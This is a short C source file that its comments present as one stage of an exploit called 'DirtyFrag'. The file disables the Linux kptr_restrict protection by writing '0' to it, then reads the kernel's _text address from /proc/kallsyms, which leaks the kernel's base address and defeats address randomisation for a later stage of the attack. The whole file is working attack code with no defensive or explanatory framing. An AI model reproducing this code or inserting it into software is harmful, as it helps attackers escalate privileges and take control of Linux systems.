// SPDX-License-Identifier: GPL-3.0-or-later
// Init-domain kallsyms stage for DirtyFrag: enable kptr_restrict=0 and read
// the current _text address from /proc/kallsyms.
#include "syscall.h"

static const char k_kptr[] = "/proc/sys/kernel/kptr_restrict";
static const char k_kallsyms[] = "/proc/kallsyms";
static const char k_zero[] = "0";

// Reads the first 16 hex characters of /proc/kallsyms into out[0..15] and
// NUL-terminates at out[16]. On failure out[0] is left empty.
void read_text(char out[24]) {
    out[0] = 0;

    // Make kallsyms show real addresses in init context.
    long pfd = SYS_openat(k_kptr, O_WRONLY, 0);
    if (pfd >= 0) {
        SYS_write(pfd, k_zero, 1);
        SYS_close(pfd);
    }

    // First line of /proc/kallsyms is: <16-hex _text> T _text
    long kfd = SYS_openat(k_kallsyms, O_RDONLY, 0);
    if (kfd >= 0) {
        long klen = SYS_read(kfd, out, 17);
        SYS_close(kfd);
        if (klen < 16) out[0] = 0;
    }
    out[16] = 0;
}
